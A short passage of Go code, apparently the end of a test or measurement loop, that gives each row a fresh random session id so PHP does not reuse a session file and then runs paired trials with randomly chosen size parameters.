			// A fresh id per row keeps PHP from serving the same session file,
			// which would pin the serialized-session chunk size.
			var idb [16]byte
			rng.Read(idb[:])
			postedId = []byte(fmt.Sprintf("%x", idb[:]))
			runPair(i, huges[rng.Intn(len(huges))], counts[rng.Intn(len(counts))], fills[rng.Intn(len(fills))])
		}
	}
}
